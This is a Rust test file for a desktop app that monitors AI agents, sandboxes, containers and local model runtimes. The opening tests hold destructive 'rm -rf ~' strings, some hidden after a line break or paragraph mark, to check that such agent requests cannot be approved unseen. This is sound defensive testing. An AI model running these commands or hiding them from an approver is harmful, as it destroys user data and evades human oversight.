        // So does a yes or no that cannot be read whole on the readout: one click answers only
        // what was read. Too wide for its line; a second line, which says what a yes grants
        // (Codex lists the permissions there) or the rest of a command; a second line after a
        // mark that ends a paragraph, which plain text draws as a line of its own; and an
        // answer of two lines. Each shows its first line, says that there is more, and leads to
        // the agent's view.
        let long = "rm -rf ".to_owned() + &"a/very/long/path/".repeat(12);
        for (title, message, first) in [
            ("Run this?", long.as_str(), None),
            (
                "If you say yes, until it next stops and waits for you:",
                "It may reach the internet.\nIt may write outside its sandbox.",
                Some("It may reach the internet. …"),
            ),
            ("Run this?\nrm -rf ~", "ls", Some("Run this? …")),
            ("Run this?", "ls\u{2029}rm -rf ~", Some("ls …")),
        ] {
            let mut app = App::new(None, Mode::LightGrey);
            let _ = app.update(sight_of(vec![asking_worker_with(Prompt::Confirm {
                title: title.to_owned(),
                message: message.to_owned(),
            })]));
            let _ = app.update(Message::Open(Open::Studio));
            assert!(!shows(&app, "Yes"), "{title:?} {message:?}");
            assert!(first.is_none_or(|first| shows(&app, first)), "{title:?} {message:?}");
            assert!(opens(clicks(&app, "Open its view"), "worker:ab12"));
        }
        let mut app = App::new(None, Mode::LightGrey);
        let _ = app.update(sight_of(vec![asking_worker_with(Prompt::Pick {
            title: "Run it?".to_owned(),
            options: vec!["Yes\nand always".to_owned(), "No".to_owned()],
        })]));
        let _ = app.update(Message::Open(Open::Studio));
        assert!(!shows(&app, "No"));
        assert!(opens(clicks(&app, "Open its view"), "worker:ab12"));
        // A question in letters that run right to left is drawn in the order it runs, with no
        // mark written out, and is answered in one click like any other that fits.
        let mut app = App::new(None, Mode::LightGrey);
        let _ = app.update(sight_of(vec![asking_worker_with(Prompt::Confirm {
            title: "Run this?".to_owned(),
            message: "rm ~/.cache/מטמון".to_owned(),
        })]));
        let _ = app.update(Message::Open(Open::Studio));
        assert_eq!(drawn(&app, "rm ~/"), "rm ~/.cache/מטמון");
        assert!(shows(&app, "Yes"));

        // An agent in a terminal takes its answer only there: no answer is offered here.
        let mut elsewhere = confirming;
        if let Detail::Agent { asks, .. } = &mut elsewhere.detail {
            asks[0].id = None;
        }
        let mut app = App::new(None, Mode::LightGrey);
        let _ = app.update(sight_of(vec![elsewhere]));
        let _ = app.update(Message::Open(Open::Studio));
        assert!(shows(&app, "Run the tests?"));
        assert!(!shows(&app, "Yes"));
        assert!(shows(&app, "Open its view"));
    }

    /// A limit is a whole number of 1 or more, a container's processors a number above 0, and
    /// memory 0.01 GB or more, the least the window shows: nothing typed sets a limit to 0.
    #[test]
    fn a_limit_is_never_set_to_zero() {
        for typed in ["0", "-1", "1.5", "two"] {
            assert!(whole(typed, "Time left").is_err(), "{typed:?} was taken");
        }
        assert_eq!(whole("1", "Time left"), Ok(1));
        for typed in ["0", "-1", "0.0001", "0.009", "NaN", "inf", "a lot"] {
            assert!(mib(typed, "Memory").is_err(), "{typed:?} was taken");
        }
        assert_eq!(mib("0.01", "Memory"), Ok(10));
        assert_eq!(mib("1.5", "Memory"), Ok(1536));

        let mut app = viewing(docker("shop-db-1", None));
        read_limits(&mut app, false);
        for typed in ["0", "-0.5"] {
            feed(
                &mut app,
                vec![Message::Limit(Limit::Cpus, typed.to_owned()), Message::Change],
            );
            assert!(app.changing.is_none(), "{typed:?} processors were asked about");
            assert!(matches!(&app.changed, Some((_, problem)) if problem.starts_with("Processors must be")));
        }
    }

    /// What the window does to a Docker container is filed under the container's own item, so
    /// that an Incus sandbox of the same name does not take it for its own: it is not in the
    /// sandbox's view, and in the log it names the container and opens the container's view.
    #[test]
    fn what_was_done_to_a_container_is_not_taken_for_a_sandbox_of_the_same_name() {
        let mut app = App::new(Some(Open::Thing("incus:ai-sandbox/web".to_owned())), Mode::LightGrey);
        let _ = app.update(Message::Watch(Update::Sight(Sight {
            items: vec![sandbox("web"), docker("web", None)],
            ..Sight::default()
        })));
        let edit = json!({"time": "2026-11-20T21:00:00.000Z", "event": "call", "call_id": "a", "session": "window-1",
            "client": "heron window", "tool": "edit", "arguments": {"env_id": sight::docker_item_id("web"), "what": "1 processor"}});
        let _ = app.update(Message::Watch(Update::Log(vec![serde_json::from_value(edit).unwrap()])));
        assert!(
            !shows(&app, "from the window: set 1 processor"),
            "the sandbox web lists what was done to the container web"
        );
        feed(
            &mut app,
            vec![
                Message::Open(Open::History),
                Message::Past(history_view::Act::Tab(history_view::Tab::Sandboxes)),
            ],
        );
        let from_log = clicks(&app, "from the window: set 1 processor");
        let [Message::Open(Open::Thing(key))] = &from_log[..] else {
            panic!("the entry in the log opens nothing");
        };
        assert_eq!(app.find(key).map(|item| item.source), Some(Source::Docker));
        assert_eq!(place(key), "the Docker container web");
        assert_eq!(place("web"), "web");
        // Opened from the log once it is gone, it is still called by its name.
        let key = key.clone();
        let _ = app.update(Message::Watch(Update::Sight(Sight {
            items: vec![sandbox("web")],
            ..Sight::default()
        })));
        feed(&mut app, from_log);
        assert!(!shows(&app, &key), "the view is titled with the key it was filed under");
        assert!(shows(&app, "It no longer exists."));
    }

    /// A change asked about for a container is not asked about the one compose made in its
    /// place: that has another id.
    #[test]
    fn a_change_asked_for_a_container_made_again_is_not_asked_about_the_new_one() {
        let mut app = viewing(docker("web", None));
        read_limits(&mut app, false);
        feed(
            &mut app,
            vec![Message::Limit(Limit::Cpus, "1".to_owned()), Message::Change],
        );
        assert!(shows(&app, "Yes, change it"));
        if let Some((_, Edit::Container { id, .. })) = &mut app.changing {
            *id = "fedcba".repeat(10);
        }
        assert!(!shows(&app, "Yes, change it"), "the new container is asked about");
    }

    /// A sandbox's card says its time to the nearest minute, as its Time left field does.
    #[test]
    fn a_sandboxs_card_and_field_say_the_same_minutes() {
        let mut item = sandbox("debian-13-abc123");
        let app = viewing(item.clone());
        if let Detail::Incus { expires_at, .. } = &mut item.detail {
            *expires_at = Some(app.now_secs() + 29 * 60 + 10);
        }
        assert_eq!(app.minutes_left(&item), Some(29));
        assert_eq!(app.doing(&item).words, "29 min left");
    }

    /// A paused container is not running on the wall, but Docker says it runs: deleted, one made
    /// with --rm is stopped at once, and the question says so.
    #[test]
    fn a_paused_container_made_with_rm_is_said_to_stop_at_once() {
        let mut paused = docker("scratch", None);
        paused.running = false;
        let mut app = viewing(paused);
        read_limits(&mut app, true);
        let delete = clicks(&app, "Delete it");
        feed(&mut app, delete);
        assert!(shows(
            &app,
            "Delete this container? Only the container goes; its volumes stay. It was made with --rm, so it \
             is stopped at once, with no time to finish what it is doing: given that time, Docker would delete \
             its unnamed volumes with it."
        ));
    }

    /// A command the action log still counts as running does not make a stopped sandbox in use
    /// or at work: one that is stopped runs none.
    #[test]
    fn a_stopped_sandbox_runs_no_command_whatever_the_log_says() {
        let mut app = App::new(None, Mode::LightGrey);
        let call = json!({"time": "2026-11-20T21:00:00.000Z", "event": "call", "call_id": "a", "session": "s", "client": "omp 1",
            "tool": "exec", "arguments": {"env_id": "debian-13-abc123", "command": "make"}});
        let _ = app.update(Message::Watch(Update::Log(vec![serde_json::from_value(call).unwrap()])));
        let Some(Happening::Action(action)) = app.history.newest_first().next() else {
            panic!("the call is not in the history");
        };
        app.now = action.at + Duration::from_secs(10);
        let mut item = sandbox("debian-13-abc123");
        assert!(app.in_use(&item) && app.doing(&item).at_work);
        item.running = false;
        assert!(!app.in_use(&item), "a stopped sandbox is in use");
        assert!(!app.doing(&item).at_work, "a stopped sandbox is at work");
    }

    /// The questions of one message share their time. When the first is answered in Tern, the
    /// second is what the window holds, not the first one's form; a question that stays the
    /// same keeps its name.
    #[test]
    fn the_next_question_of_one_message_takes_the_place_of_the_first() {
        let asking = |legend: &str| {
            let mut item = asking_worker();
            if let Detail::Agent { asks, worker, pane, .. } = &mut item.detail {
                // An agent in Tern, whose questions OMP does not name to the window.
                *worker = None;
                *pane = Some(3);
                asks[0].id = None;
                asks[0].prompt = Prompt::Form {
                    html: format!("<form><fieldset><legend>{legend}</legend><input name=\"a\"></fieldset></form>"),
                };
            }
            item
        };
        let mut app = App::new(None, Mode::LightGrey);
        let mut keys = Vec::new();
        for legend in ["First?", "Second?", "Second?"] {
            let _ = app.update(Message::Watch(Update::Sight(Sight {
                items: vec![asking(legend)],
                ..Sight::default()
            })));
            let held: Vec<String> = app.forms.values().map(|(form, _)| form.headline()).collect();
            assert_eq!(held, [legend]);
            keys.extend(app.forms.keys().cloned());
        }
        assert!(keys[0] != keys[1] && keys[1] == keys[2]);
    }

    /// "Open a shell" is offered in the view of a running machine of any project, and how it
    /// went shows under the buttons. The shell is opened by the machine's project and name.
    #[test]
    fn a_running_machine_opens_a_shell_from_its_view() {
        static OPENED: std::sync::Mutex<Vec<(String, String)>> = std::sync::Mutex::new(Vec::new());
        fn opened(project: &str, name: &str) -> anyhow::Result<String> {
            OPENED
                .lock()
                .unwrap_or_else(std::sync::PoisonError::into_inner)
                .push((project.to_owned(), name.to_owned()));
            match project {
                "lab" => anyhow::bail!("Tern could not open a tab: there is no session"),
                _ => Ok("Opened a shell in a new Tern tab.".to_owned()),
            }
        }
        let mut app = viewing(sandbox("debian-13-abc123"));
        app.shell_opener = opened;
        let open = clicks(&app, "Open a shell");
        assert!(matches!(&open[..], [Message::Shell(item)] if item == "incus:ai-sandbox/debian-13-abc123"));
        let opening = app.update(Message::Shell("incus:ai-sandbox/debian-13-abc123".to_owned()));
        feed(&mut app, outputs(opening));
        assert!(shows(&app, "Opened a shell in a new Tern tab."));

        // A machine of another project has a shell too, but no snapshots: the window changes
        // nothing outside Heron's own project.
        let mut own = sandbox("box");
        own.id = "incus:lab/box".to_owned();
        own.ending = None;
        if let Detail::Incus { project, template, .. } = &mut own.detail {
            *project = "lab".to_owned();
            *template = None;
        }
        let mut app = viewing(own.clone());
        app.shell_opener = opened;
        assert!(!shows(&app, "Take a snapshot"));
        let open = clicks(&app, "Open a shell");
        assert!(matches!(&open[..], [Message::Shell(item)] if item == "incus:lab/box"));
        let opening = app.update(Message::Shell("incus:lab/box".to_owned()));
        feed(&mut app, outputs(opening));
        assert!(shows(&app, "Tern could not open a tab: there is no session"));
        let opened = OPENED.lock().unwrap_or_else(std::sync::PoisonError::into_inner).clone();
        assert_eq!(
            opened,
            [
                ("ai-sandbox".to_owned(), "debian-13-abc123".to_owned()),
                ("lab".to_owned(), "box".to_owned())
            ]
        );

        // A machine that does not run has no shell to open.
        own.running = false;
        assert!(!shows(&viewing(own), "Open a shell"));
    }

    /// A sandbox's view lists its snapshots, newest first, with when each was taken. One is
    /// taken by the name typed, checked as the sandbox server checks it; restoring or deleting
    /// one asks first, and "No" does nothing.
    #[test]
    fn a_snapshot_is_taken_by_its_name_and_restoring_or_deleting_one_asks_first() {
        static DONE: std::sync::Mutex<Vec<(String, change::Snapshot)>> = std::sync::Mutex::new(Vec::new());
        fn done(sandbox: &str, deed: &change::Snapshot) -> anyhow::Result<String> {
            DONE.lock()
                .unwrap_or_else(std::sync::PoisonError::into_inner)
                .push((sandbox.to_owned(), deed.clone()));
            Ok(match deed {
                change::Snapshot::Take(name) => format!("Took the snapshot {name}."),
                change::Snapshot::Restore(name) => format!("Restored {name}."),
                change::Snapshot::Delete(name) => format!("Deleted the snapshot {name}."),
            })
        }
        let mut app = viewing(sandbox("debian-13-abc123"));
        app.snapshotter = done;
        let read = Seen::Snapshots(vec![heron_core::incus::Snapshot {
            name: "before-build".to_owned(),
            created_at: "2026-11-23T21:45:17Z".to_owned(),
        }]);
        let want = Want::Snapshots {
            name: "debian-13-abc123".to_owned(),
        };
        let _ = app.update(Message::View((want, read)));
        // The view is looked at twelve minutes after the snapshot was taken.
        let later = |app: &mut App| app.now = UNIX_EPOCH + Duration::from_secs(1_795_470_317 + 12 * 60);
        later(&mut app);
        assert!(shows(&app, "before-build") && shows(&app, "taken 12 min ago"));

        // A name the server would refuse is said to be wrong at once, and nothing is done.
        feed(&mut app, vec![Message::SnapshotName("Before Build".to_owned())]);
        let take = clicks(&app, "Take a snapshot");
        assert!(matches!(&take[..], [Message::Snapshot(change::Snapshot::Take(name))] if name == "Before Build"));
        feed(&mut app, take);
        assert!(shows(&app, SNAPSHOT_NAMES));

        feed(&mut app, vec![Message::SnapshotName(" after-tests ".to_owned())]);
        let taking = app.update(Message::Snapshot(change::Snapshot::Take(" after-tests ".to_owned())));
        assert!(shows(&app, "Taking the snapshot…"));
        // A second click or Enter while it is taken does nothing more.
        let again = app.update(Message::Snapshot(change::Snapshot::Take("after-tests".to_owned())));
        assert!(outputs(again).is_empty(), "a second take ran beside the first");
        // Typing the next name meanwhile keeps the sign that the first is still being taken.
        feed(&mut app, vec![Message::SnapshotName("next-one".to_owned())]);
        assert!(shows(&app, "Taking the snapshot…"));
        feed(&mut app, outputs(taking));
        assert!(shows(&app, "Took the snapshot after-tests."));
        assert_eq!(
            app.snapshot_name, "next-one",
            "the name typed since went with the one taken"
        );
        feed(&mut app, vec![Message::SnapshotName(" after-tests ".to_owned())]);
        let taking = app.update(Message::Snapshot(change::Snapshot::Take(" after-tests ".to_owned())));
        feed(&mut app, outputs(taking));
        assert!(
            app.snapshot_name.is_empty(),
            "the name of the snapshot taken stays in its field"
        );

        later(&mut app);
        let restore = clicks(&app, "Restore");
        assert!(matches!(&restore[..], [Message::Snapshot(change::Snapshot::Restore(name))] if name == "before-build"));
        feed(&mut app, restore);
        later(&mut app);
        assert!(shows(
            &app,
            "Restore before-build? Everything done in it since it was taken, 12 min ago, is lost, and what runs \
             in it is stopped. What it may use goes back to what it was then; its time limit stays as it is."
        ));
        says_no(&mut app);
        assert!(app.snapshotting.is_none());

        later(&mut app);
        let delete = clicks(&app, "Delete");
        assert!(matches!(&delete[..], [Message::Snapshot(change::Snapshot::Delete(name))] if name == "before-build"));
        feed(&mut app, delete);
        later(&mut app);
        assert!(shows(
            &app,
            "Delete the snapshot before-build, taken 12 min ago? The sandbox can no longer go back to it."
        ));
        let yes = clicks(&app, "Yes, delete it");
        assert!(matches!(&yes[..], [Message::SnapshotNow]));
        let deleting = app.update(Message::SnapshotNow);
        assert!(shows(&app, "Deleting the snapshot…"));
        feed(&mut app, outputs(deleting));
        assert!(shows(&app, "Deleted the snapshot before-build."));
        let done = DONE.lock().unwrap_or_else(std::sync::PoisonError::into_inner).clone();
        assert_eq!(
            done,
            [
                (
                    "debian-13-abc123".to_owned(),
                    change::Snapshot::Take("after-tests".to_owned())
                ),
                (
                    "debian-13-abc123".to_owned(),
                    change::Snapshot::Take("after-tests".to_owned())
                ),
                (
                    "debian-13-abc123".to_owned(),
                    change::Snapshot::Delete("before-build".to_owned())
                ),
            ]
        );
    }

    /// The agent Heron started of `asking_worker`, at work or waiting for you, with no question.
    fn worker_that(works: bool) -> Item {
        let mut item = asking_worker();
        item.active = works;
        item.now = if works { "working" } else { "waiting for you" }.to_owned();
        if let Detail::Agent {
            asks,
            worker: Some(worker),
            ..
        } = &mut item.detail
        {
            asks.clear();
            worker.said = (!works).then(|| "The colour is **blue**.".to_owned());
        }
        item
    }

    fn sight_of(items: Vec<Item>) -> Message {
        Message::Watch(Update::Sight(Sight {
            items,
            ..Sight::default()
        }))
    }

    #[test]
    fn an_agent_that_starts_to_wait_is_told_of_only_while_the_window_is_behind() {
        let mut app = App::new(None, Mode::LightGrey);
        // A notification whose "Open" is clicked at once.
        app.notifier = |_| Ok(true);
        let first = app.update(sight_of(vec![worker_that(true)]));
        assert_eq!(first.units(), 0, "what is so when the window opens is no news");
        let opened = outputs(app.update(sight_of(vec![worker_that(false)])));
        assert!(matches!(&opened[..], [Message::Raise(item)] if item == "worker:ab12"));
        // Its "Open" opens the agent's view.
        feed(&mut app, opened);
        assert_eq!(app.open, Some(Open::Thing("worker:ab12".to_owned())));

        // In front of you, the window tells nothing: you see it there.
        let _ = app.update(Message::Focus(true));
        let _ = app.update(sight_of(vec![worker_that(true)]));
        assert_eq!(app.update(sight_of(vec![worker_that(false)])).units(), 0);
        // Behind another one, with notifications switched off, nothing either. These switches
        // were not loaded from the user's settings, so turning them writes nothing.
        let _ = app.update(Message::Focus(false));
        let _ = app.update(Message::Switch(Switch::Notify));
        let _ = app.update(sight_of(vec![worker_that(true)]));
        assert_eq!(app.update(sight_of(vec![worker_that(false)])).units(), 0);
        let _ = app.update(Message::Switch(Switch::Notify));
        let _ = app.update(sight_of(vec![worker_that(true)]));
        assert!(app.update(sight_of(vec![worker_that(false)])).units() > 0);
        // The same look again is no news.
        assert_eq!(app.update(sight_of(vec![worker_that(false)])).units(), 0);
    }

    #[test]
    fn the_switches_at_the_foot_turn_notifications_and_keeping_awake_off_and_on() {
        let mut app = App::new(None, Mode::LightGrey);
        for (switch, words) in Switch::BOTH {
            let off = clicks(&app, words);
            assert!(matches!(&off[..], [Message::Switch(clicked)] if *clicked == switch));
            feed(&mut app, off);
            assert!(!app.switches.is_on(switch));
            let on = clicks(&app, words);
            feed(&mut app, on);
            assert!(app.switches.is_on(switch));
        }
    }

    #[test]
    fn the_pc_is_kept_awake_while_something_is_in_use_and_the_top_line_says_so() {
        let mut app = App::new(None, Mode::LightGrey);
        assert!(!app.awake.is_held());
        let _ = app.update(sight_of(vec![worker_that(true)]));
        assert!(app.awake.is_held() && app.awake.is_for(["Pick a colour"].into_iter()));
        assert_eq!(app.subtitle(), "1 agent · keeping the PC awake");
        assert!(shows(&app, &app.subtitle()));
        // Switched off, the lock goes at once.
        let _ = app.update(Message::Switch(Switch::Awake));
        assert!(!app.awake.is_held());
        assert!(!app.subtitle().contains(AWAKE));
        let _ = app.update(Message::Switch(Switch::Awake));
        assert!(app.awake.is_held());
        // The agent has finished: nothing is in use, and the lock goes.
        let _ = app.update(sight_of(vec![worker_that(false)]));
        assert!(!app.awake.is_held());
        assert!(!app.subtitle().contains(AWAKE));
    }

    /// Ollama as a service of the system, holding one model.
    fn ollama(runtime: &str) -> Item {
        Item {
            id: "process:1611".to_owned(),
            source: Source::Process,
            kind: Kind::Model,
            isolation: Isolation::Process,
            name: "Ollama".to_owned(),
            running: true,
            started_by: "systemd service ollama".to_owned(),
            owner: None,
            uses: Uses::default(),
            now: "bge-m3-vault loaded".to_owned(),
            active: false,
            since: None,
            detail: Detail::Model {
                runtime: runtime.to_owned(),
                pid: 1611,
                loaded: vec![crate::model::Loaded {
                    name: "bge-m3-vault".to_owned(),
                    memory_mib: 657,
                    gpu_mib: 657,
                    context: 4096,
                    ..crate::model::Loaded::default()
                }],
            },
            ending: Some(Ending::SystemService {
                unit: "ollama.service".to_owned(),
            }),
        }
    }

    #[test]
    fn a_model_ollama_holds_is_unloaded_from_its_view_without_a_question() {
        static ASKED: std::sync::Mutex<Vec<String>> = std::sync::Mutex::new(Vec::new());
        fn kept(model: &str) -> anyhow::Result<()> {
            ASKED
                .lock()
                .unwrap_or_else(std::sync::PoisonError::into_inner)
                .push(model.to_owned());
            Ok(())
        }
        let mut app = viewing(ollama("ollama"));
        // The real Ollama keeps its model: the unloading is only kept here.
        app.unloader = kept;
        let unload = clicks(&app, UNLOAD);
        assert!(
            matches!(&unload[..], [Message::Unload { item, model }] if item == "process:1611" && model == "bge-m3-vault")
        );
        let work = app.update(unload.into_iter().next().unwrap());
        assert!(work.units() > 0);
        assert!(shows(&app, "Unloading bge-m3-vault…"));
        // The work starts at once, on a thread of its own.
        let asked = || ASKED.lock().unwrap_or_else(std::sync::PoisonError::into_inner).clone();
        for _ in 0..100 {
            if asked().is_empty() {
                thread::sleep(Duration::from_millis(10));
            }
        }
        assert_eq!(asked(), ["bge-m3-vault"]);
        let refused = "bge-m3-vault could not be unloaded: Ollama answered: HTTP/1.1 404 Not Found";
        let _ = app.update(Message::Done("process:1611".to_owned(), Err(refused.to_owned())));
        assert!(shows(&app, refused));
        // Only Ollama is known to let go of a model when asked.
        assert!(!shows(&viewing(ollama("llama-server")), UNLOAD));
    }

    #[test]
    fn a_runtimes_view_says_where_each_model_sits_how_fast_it_is_and_what_would_fit() {
        use crate::{
            model::{Loaded, OnCard, Speed},
            sources::runtimes::{Installed, Report, Runtime},
        };
        let swap = ollama("llama-swap");
        let mut app = viewing(swap.clone());
        // The dials of the panel: card 0 with 8.1 GB free, card 1 with 10.2 GB.
        let _ = app.update(Message::Watch(Update::Sight(Sight {
            items: vec![swap],
            meters: vec![
                Meter::new(Gauge::Ram, "RAM", 11_878, 30_983),
                Meter::new(Gauge::Card(0), "RTX 2080 Ti", 3_013, 11_264),
                Meter::new(Gauge::Card(1), "RTX 2080 Ti", 868, 11_264),
            ],
            ..Sight::default()
        })));
        let report = Report {
            loaded: vec![Loaded {
                name: "qwen3-8b".to_owned(),
                context: 8192,
                in_ram_percent: Some(51),
                cards: vec![OnCard { card: 1, mib: 3300 }],
                speed: Speed {
                    tokens_per_second: Some(41),
                    answering: Some(1),
                    waiting: None,
                },
                ..Loaded::default()
            }],
            installed: vec![
                Installed {
                    name: "phi4-14b".to_owned(),
                    mib: Some(8633),
                },
                Installed {
                    name: "gemma".to_owned(),
                    mib: None,
                },
            ],
            ..Report::default()
        };
        let asked = Want::Runtime {
            runtime: Runtime::LlamaSwap,
            pid: 1611,
        };
        let _ = app.update(Message::View((asked, Seen::Runtime(report))));
        for words in [
            "qwen3-8b",
            "3.2 GB on card 1",
            "51% of it is in the PC's memory: it runs slower",
            "reads 8192 tokens at once",
            "answering 1 request",
            "about 41 tokens a second when it answers",
            "Could be loaded",
            "phi4-14b",
            "8.4 GB",
            "needs about 10.1 GB: needs both cards, 18.2 GB free on them",
            "its size is not told, so whether it fits is not known",
            "What each needs is an estimate: its file and a fifth more, for what it keeps of what it reads (its KV \
             cache) and room to work. A card has room for it only beside the 1.0 GB llama.cpp leaves free.",
            // llama-swap's models lie where its command line puts them: accepting is all there is.
            STARTED_SO,
            ACCEPT,
        ] {
            assert!(shows(&app, words), "the view does not show {words:?}");
        }
        assert!(
            !shows(&app, RELOAD),
            "loading again is offered where it changes nothing"
        );
        // What the runtime said replaces what the wall knew.
        assert!(!shows(&app, "bge-m3-vault"));

        // A runtime that cannot be asked says why, where its models would be.
        let off = Item {
            detail: Detail::Model {
                runtime: "lm-studio".to_owned(),
                pid: 1611,
                loaded: Vec::new(),
            },
            ..ollama("lm-studio")
        };
        let mut app = viewing(off);
        let why = "LM Studio's server is off: other programs, and this window, can ask it only while it runs";
        let asked = Want::Runtime {
            runtime: Runtime::LmStudio,
            pid: 1611,
        };
        let _ = app.update(Message::View((asked, Seen::Nothing(why.to_owned()))));
        assert!(shows(&app, why));
    }

    /// A model Ollama holds with `percent` of it in the PC's memory, kept for 44 more minutes.
    fn spilled(name: &str, memory_mib: u64, percent: u32) -> Loaded {
        let now = SystemTime::now().duration_since(UNIX_EPOCH).unwrap().as_secs();
        Loaded {
            name: name.to_owned(),
            memory_mib,
            gpu_mib: memory_mib * u64::from(100 - percent) / 100,
            context: 8192,
            unloads_at: Some(now + 2640),
            in_ram_percent: Some(percent),
            ..Loaded::default()
        }
    }

    /// Ollama holding `loaded`.
    fn ollama_holding(loaded: Vec<Loaded>) -> Item {
        Item {
            detail: Detail::Model {
                runtime: "ollama".to_owned(),
                pid: 1611,
                loaded,
            },
            ..ollama("ollama")
        }
    }

    #[test]
    fn a_runtimes_card_warns_of_a_spilled_model_until_it_is_accepted() {
        let mut app = App::new(None, Mode::LightGrey);
        let both = vec![spilled("bge-m3", 1234, 93), spilled("phi4:14b", 9357, 48)];
        let _ = app.update(sight_of(vec![ollama_holding(both)]));
        // The readout says so whichever tab is open; the runtime's card is on "This PC".
        assert!(shows(&app, "1 warns"));
        let _ = app.update(Message::Tab(wall::Tab::Pc));
        // The one with the most of it there.
        assert!(shows(&app, "93% in RAM: slower"));
        let accept = |model: &str, percent| Message::Accept {
            runtime: "ollama".to_owned(),
            model: model.to_owned(),
            percent,
        };
        let _ = app.update(accept("bge-m3", 93));
        // Still said, as a fact among what Ollama uses; and the other model still warns.
        assert!(shows(&app, "93% in RAM"));
        assert!(!shows(&app, "93% in RAM: slower"));
        assert!(shows(&app, "48% in RAM: slower"));
        let _ = app.update(accept("phi4:14b", 48));
        assert!(shows(&app, "93% in RAM"));
        assert!(!shows(&app, "48% in RAM: slower"));
        assert!(!shows(&app, "1 warns"));
        // Taken back, it warns as before.
        let _ = app.update(Message::WarnAgain {
            runtime: "ollama".to_owned(),
            model: "bge-m3".to_owned(),
        });
        assert!(shows(&app, "93% in RAM: slower"));
    }

    #[test]
    fn a_spilled_model_is_loaded_again_where_it_would_fit_or_accepted_from_its_view() {
        use crate::{
            model::OnCard,
            sources::runtimes::{Report, Runtime},
        };
        // The real Ollama keeps its models: what would be asked of it is only kept here.
        static ASKED: std::sync::Mutex<Vec<String>> = std::sync::Mutex::new(Vec::new());
        fn kept(words: String) {
            ASKED
                .lock()
                .unwrap_or_else(std::sync::PoisonError::into_inner)
                .push(words);
        }
        fn unloaded(model: &str) -> anyhow::Result<()> {
            kept(format!("unload {model}"));
            Ok(())
        }
        fn loaded(model: &str, context: u64, keep_secs: Option<u64>) -> anyhow::Result<u32> {
            let as_before = keep_secs.is_some_and(|secs| (2600..=2640).contains(&secs));
            kept(format!("load {model}, reading {context}, kept as before: {as_before}"));
            Ok(0)
        }
        // The wall with the cards this free, as they say themselves.
        let seen = |loaded: Vec<Loaded>, free: [u64; 2]| {
            let card = |index: u32, free: u64| Meter {
                free_mib: free,
                ..Meter::new(Gauge::Card(index), "RTX 2080 Ti", 10_813 - free, 11_264)
            };
            Message::Watch(Update::Sight(Sight {
                items: vec![ollama_holding(loaded)],
                meters: vec![
                    Meter::new(Gauge::Ram, "RAM", 11_878, 30_983),
                    card(0, free[0]),
                    card(1, free[1]),
                ],
                ..Sight::default()
            }))
        };
        let bge = || spilled("bge-m3", 1234, 93);
        let warning = "93% of it is in the PC's memory: it runs slower";
        let accepted = "93% of it is in the PC's memory, which you accepted";

        let mut app = viewing(ollama_holding(vec![bge()]));
        app.unloader = unloaded;
        app.loader = loaded;
        // Before the cards have told how free they are, loading again is not offered.
        assert!(shows(&app, warning) && !shows(&app, RELOAD));
        let _ = app.update(seen(vec![bge()], [8477, 9235]));
        assert!(shows(&app, "It would fit on card 1 now."));
        let reload = clicks(&app, RELOAD);
        assert!(matches!(
            &reload[..],
            [Message::Reload { item, model, context: 8192, unloads_at: Some(_) }]
                if item == "process:1611" && model == "bge-m3"
        ));
        let work = app.update(reload.into_iter().next().unwrap());
        assert!(shows(&app, "Loading bge-m3 again…"));
        feed(&mut app, outputs(work));
        let asked = ASKED.lock().unwrap_or_else(std::sync::PoisonError::into_inner).clone();
        assert_eq!(
            asked,
            ["unload bge-m3", "load bge-m3, reading 8192, kept as before: true"]
        );
        assert!(shows(&app, "bge-m3 is loaded again, all of it on a graphics card."));

        // Accepted: said as a plain fact, with the way back, and loading again still offered.
        let accept = clicks(&app, ACCEPT);
        assert!(matches!(
            &accept[..],
            [Message::Accept { runtime, model, percent: 93 }] if runtime == "ollama" && model == "bge-m3"
        ));
        feed(&mut app, accept);
        assert!(shows(&app, accepted) && !shows(&app, warning) && !shows(&app, ACCEPT));
        assert!(shows(&app, RELOAD));
        // Another model that spills meanwhile warns, and so does this one once it has clearly
        // more in the PC's memory than was accepted.
        let _ = app.update(seen(vec![bge(), spilled("phi4:14b", 9357, 48)], [8477, 9235]));
        assert!(shows(&app, accepted));
        assert!(shows(&app, "48% of it is in the PC's memory: it runs slower"));
        assert!(shows(&app, "It would fit on cards 0 and 1 together now."));
        let _ = app.update(Message::Accept {
            runtime: "ollama".to_owned(),
            model: "bge-m3".to_owned(),
            percent: 20,
        });
        let _ = app.update(seen(vec![bge()], [8477, 9235]));
        assert!(shows(
            &app,
            "93% of it is in the PC's memory, more than the 20% you accepted: it runs slower"
        ));
        let accept = clicks(&app, ACCEPT);
        feed(&mut app, accept);
        assert!(shows(&app, accepted));
        let again = clicks(&app, WARN_AGAIN);
        assert!(matches!(
            &again[..],
            [Message::WarnAgain { runtime, model }] if runtime == "ollama" && model == "bge-m3"
        ));
        feed(&mut app, again);
        assert!(shows(&app, warning) && shows(&app, ACCEPT));

        // The cards as full as on 2026-11-28, when it spilled: no button that does nothing, but
        // what holds each card. What the model itself holds there would come free, and is not
        // enough.
        let _ = app.update(seen(vec![bge()], [1299, 1298]));
        let other = |card, name: &str, mib| Other {
            card,
            name: name.to_owned(),
            mib,
        };
        let report = Report {
            loaded: vec![Loaded {
                cards: vec![OnCard { card: 0, mib: 324 }, OnCard { card: 1, mib: 306 }],
                ..bge()
            }],
            others: vec![
                other(0, "python", 7490),
                other(0, "tern", 428),
                other(0, "coolercontrol", 178),
                other(1, "python", 8242),
                other(1, "python", 1284),
            ],
            ..Report::default()
        };
        let asked = Want::Runtime {
            runtime: Runtime::Ollama,
            pid: 1611,
        };
        let _ = app.update(Message::View((asked, Seen::Runtime(report))));
        for words in [
            warning,
            "It would not fit on a graphics card now: it needs about 1.2 GB, beside the 1.0 GB llama.cpp leaves \
             free on each.",
            "Card 0 has 1.3 GB free: python holds 7.3 GB and tern holds 428 MB.",
            "Card 1 has 1.3 GB free: python holds 8.0 GB and python holds 1.3 GB.",
            ACCEPT,
        ] {
            assert!(shows(&app, words), "the view does not show {words:?}");
        }
        assert!(!shows(&app, RELOAD), "loading again is offered where it would not help");
    }

    #[test]
    fn a_card_tells_how_warm_it_is_and_one_too_hot_is_warned_of() {
        let health = |celsius, slowed| Health {
            celsius: Some(celsius),
            watts: Some(73),
            watts_limit: Some(250),
            fan_percent: Some(52),
            slowed,
        };
        let mut app = viewing(ollama("ollama"));
        let card = |health| crate::sources::gpu::Card {
            name: "RTX 2080 Ti".to_owned(),
            used_mib: 3092,
            total_mib: 11264,
            busy_percent: 21,
            health,
        };
        let cards = Seen::Cards(vec![card(health(44, false)), card(health(88, true))]);
        let _ = app.update(Message::View((Want::Cards, cards)));
        for words in [
